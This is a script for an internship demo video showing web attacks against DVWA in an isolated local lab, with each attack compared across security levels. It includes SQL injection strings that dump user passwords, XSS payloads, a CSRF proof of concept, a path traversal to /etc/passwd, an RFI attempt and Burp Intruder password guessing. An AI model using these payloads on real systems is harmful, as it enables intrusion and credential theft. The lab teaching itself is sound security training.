# Task 3 Demo Video Script (8 minutes)

## Before recording
```bash
sudo systemctl stop nginx
sudo systemctl start dvwa
curl -I http://127.0.0.1:42001/
```
Browser: log in `admin`/`password` → Setup/Reset DB → Create/Reset Database → login again → DVWA Security = Low.

## 0:00-0:30 — Intro
State name, internship, Task 3 Web Application Security, lab is isolated (DVWA on Kali).

## 0:30-1:45 — SQL Injection
- SQL Injection (Low): `1' OR '1'='1`, then `1' UNION SELECT user,password FROM users -- -`
- Security → High: same payload via session popup — still dumps all data
- Security → Impossible: same payload — blocked, prepared statements

## 1:45-2:45 — XSS
- Security → Low
- XSS (Stored): `<script>alert('Stored XSS')</script>` → reload → alert fires
- XSS (Reflected) URL: `?name=<script>alert('Reflected XSS')</script>`
- Security → High: same reflected URL — stripped, no alert

## 2:45-3:45 — CSRF
- Security → Low
- Open `file:///home/aniltalluri/task3/csrf-poc.html` → password silently changed
- Logout → login with new password → Reset DB
- Security → High: reopen PoC file — fails, no token

## 3:45-4:45 — File Inclusion
- Security → Low
- File Inclusion URL: `?page=../../../../../../etc/passwd` → shows file
- Start local server: `python3 -m http.server 8888` in `~/task3/rfi-host`
- RFI URL: `?page=http://127.0.0.1:8888/evil.txt` → blank, blocked

## 4:45-6:15 — Burp Suite
- Open Burp, Proxy > Intercept on, open embedded browser
- Logout/login on DVWA login page
- Edit intercepted `password` field → Forward → "Login failed"
- HTTP history → Send to Intruder → mark `§password§` → payload list → Start attack → show results

## 6:15-7:15 — Security Headers
- `cat /etc/dvwa/vhost/dvwa-nginx.conf`
- `curl -I http://127.0.0.1:42001/` → show 5 headers
- securityheaders.com scan of example.com → show F grade for comparison

## 7:15-8:00 — Wrap-up
Summarize findings, show GitHub repo, thank ApexPlanet.
